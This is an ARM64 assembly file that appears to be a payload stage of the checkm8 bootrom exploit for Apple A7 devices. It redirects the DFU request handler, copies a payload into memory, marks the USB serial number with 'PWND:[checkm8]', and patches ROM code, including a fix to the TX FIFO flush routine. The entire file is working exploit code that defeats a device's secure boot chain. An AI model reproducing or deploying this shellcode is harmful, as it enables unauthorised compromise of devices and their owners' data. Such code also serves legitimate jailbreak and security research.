/* Copyright 2023 0x7ff
 *
 * Licensed under the Apache License, Version 2.0 (the "License");
 * you may not use this file except in compliance with the License.
 * You may obtain a copy of the License at
 *
 * http://www.apache.org/licenses/LICENSE-2.0
 *
 * Unless required by applicable law or agreed to in writing, software
 * distributed under the License is distributed on an "AS IS" BASIS,
 * WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
 * See the License for the specific language governing permissions and
 * limitations under the License.
 */
.text
.align 2

.pool
.set payload_dest,                        0x7FFFFFF0
.set dfu_handle_bus_reset,                0x7FFFFFF1
.set dfu_handle_request,                  0x7FFFFFF2
.set payload_off,                         0x7FFFFFF3
.set payload_sz,                          0x7FFFFFF4
.set memcpy_addr,                         0x7FFFFFF5
.set gUSBSerialNumber,                    0x7FFFFFF6
.set usb_create_string_descriptor,        0x7FFFFFF7
.set usb_serial_number_string_descriptor, 0x7FFFFFF8
.set patch_addr,                          0x7FFFFFF9

.global _main
_main:
	stp x29, x30, [sp, #-0x10]!
	ldr x0, =payload_dest
	ldr x2, =dfu_handle_bus_reset
	str xzr, [x2]
	ldr x2, =dfu_handle_request
	add x1, x0, #0xC
	str x1, [x2]
	adr x1, _main
	ldr x2, =payload_off
	add x1, x1, x2
	ldr x2, =payload_sz
	ldr x3, =memcpy_addr
	blr x3
	ldr x0, =gUSBSerialNumber
_find_zero_loop:
	add x0, x0, #1
	ldrb w1, [x0]
	cbnz w1, _find_zero_loop
	adr x1, PWND_STR
	ldp x2, x3, [x1]
	stp x2, x3, [x0]
	ldr x0, =gUSBSerialNumber
	ldr x1, =usb_create_string_descriptor
	blr x1
	ldr x1, =usb_serial_number_string_descriptor
	strb w0, [x1]
	mov w0, #0xD2800000
	ldr x1, =patch_addr
	str w0, [x1]

	/* A7 ROM's TX FIFO flush (0x1000044EC) never sets TxFFlsh, so a ZLP armed at the */
	/* bus reset survives and EP0 replies lag by one. Fix it like iBoot does, call it. */
	/* movz/movk only, the literal pool has to stay the same as notA9.                */
	movz x1, #0x4520
	movk x1, #0x1, lsl #32
	movz w0, #0x1820
	movk w0, #0x2A00, lsl #16
	str w0, [x1]                    /* orr w0, w1, w0, lsl #6 */
	movz w0, #0x321B, lsl #16
	str w0, [x1, #4]                /* orr w0, w0, #0x20 */
	dc cvau, x1
	dsb ish
	ic ivau, x1
	dsb ish
	isb
	sub x1, x1, #0x34
	mov w0, #0x10                   /* all TX FIFOs */
	blr x1

	ldp x29, x30, [sp], #0x10
	ret

.balign 8                           /* keep PWND_STR + pool contiguous */
PWND_STR:
.asciz " PWND:[checkm8]"
